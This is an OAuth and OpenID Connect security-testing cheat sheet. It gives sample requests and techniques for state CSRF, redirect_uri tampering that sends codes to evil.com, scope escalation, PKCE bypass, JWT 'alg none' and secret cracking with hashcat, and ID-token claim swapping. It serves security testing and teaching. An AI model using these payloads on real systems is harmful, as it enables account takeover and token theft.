---
title: "OAuth and OIDC Cheat Sheet: Redirects, Tokens and PKCE Testing"
description: >-
  OAuth and OpenID Connect tests for state validation, redirect URIs, code interception, token scopes, PKCE and identity claim enforcement.
icon: link
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# OAuth / OIDC

## OAuth / OIDC — Cheat Sheet

{% hint style="info" %}
**What is OAuth / OIDC?**

OAuth delegates access through tokens, while OpenID Connect adds authenticated identity claims. Security depends on binding each authorization response to the correct browser flow, client, redirect URI, issuer, and token purpose.
{% endhint %}

<details open>

<summary>Missing State Parameter (CSRF)</summary>

{% code title="No state parameter" overflow="wrap" %}
```text
GET /oauth/authorize?client_id=app&redirect_uri=https://app.com/callback&response_type=code
```
{% endcode %}

{% code title="Test: can attacker set state to a fixed value?" overflow="wrap" %}
```text
GET /oauth/authorize?client_id=app&redirect_uri=https://app.com/callback&response_type=code&state=ATTACKER_CONTROLLED_VALUE
```
{% endcode %}

</details>

<details open>

<summary>Open Redirect in redirect_uri</summary>

{% code title="Direct redirect bypass" overflow="wrap" %}
```text
GET /oauth/authorize?client_id=app&redirect_uri=https://evil.com&response_type=code
```
{% endcode %}

{% code title="Subdomain confusion" overflow="wrap" %}
```text
GET /oauth/authorize?client_id=app&redirect_uri=https://app.com.evil.com&response_type=code
```
{% endcode %}

{% code title="Path traversal in redirect_uri" overflow="wrap" %}
```text
GET /oauth/authorize?client_id=app&redirect_uri=https://app.com/callback/../../../redirect?url=https://evil.com&response_type=code
```
{% endcode %}

{% code title="CRLF injection in redirect_uri" overflow="wrap" %}
```text
GET /oauth/authorize?client_id=app&redirect_uri=https://app.com/callback%0a%0dhttps://evil.com&response_type=code
```
{% endcode %}

</details>

<details open>

<summary>Authorization Code Interception</summary>

{% code title="Auth code leaks via Referer header" overflow="wrap" %}
```text
Check Referer header on callback page — code may leak in Referer to third-party scripts
```
{% endcode %}

{% code title="Auth code in server logs or analytics" overflow="wrap" %}
```text
Look for auth code in server-side logs, analytics, or CDN access logs
```
{% endcode %}

{% code title="Implicit flow: token in URL fragment — visible to browser history and JS" overflow="wrap" %}
```text
GET /oauth/authorize?client_id=app&redirect_uri=https://app.com/callback&response_type=token
```
{% endcode %}

</details>

<details open>

<summary>Token Scope Escalation</summary>

{% code title="Add extra scopes to token request" overflow="wrap" %}
```text
POST /oauth/token
scope=admin openid profile
```
{% endcode %}

{% code title="Modify scope in authorization request URL" overflow="wrap" %}
```text
GET /oauth/authorize?client_id=app&scope=admin+openid+profile&response_type=code
```
{% endcode %}

</details>

<details open>

<summary>PKCE Bypass</summary>

{% code title="PKCE bypass: server may not validate code_verifier" overflow="wrap" %}
```text
Remove code_verifier from token exchange POST body and test if server still returns token
```
{% endcode %}

{% code title="Test if plain PKCE challenge method is accepted (weaker than S256)" overflow="wrap" %}
```text
POST /oauth/token with code_challenge_method=plain instead of S256
```
{% endcode %}

</details>

<details open>

<summary>JWT as Access Token Attacks</summary>

{% code title="Algorithm confusion: remove signature — server may accept unsigned token" overflow="wrap" %}
```json
{"alg":"none"}
```
{% endcode %}

{% code title="Weak HS256 secret: crack JWT offline" overflow="wrap" %}
```bash
hashcat -m 16500 jwt_token.txt rockyou.txt
```
{% endcode %}

{% code title="alg confusion attack" overflow="wrap" %}
```json
{"alg":"HS256"}
```
{% endcode %}

</details>

<details open>

<summary>Common OIDC Attacks</summary>

{% code title="ID token audience bypass: aud claim may not be validated" overflow="wrap" %}
```text
Decode ID token and check if "aud" claim is validated — swap aud to another client_id
```
{% endcode %}

{% code title="Nonce replay: nonce may not be validated" overflow="wrap" %}
```text
Replay ID token with old nonce value — check if server rejects replays
```
{% endcode %}

{% code title="sub claim IDOR: access another user account" overflow="wrap" %}
```text
Decode ID token, swap "sub" claim to another user ID, re-sign and submit
```
{% endcode %}

</details>
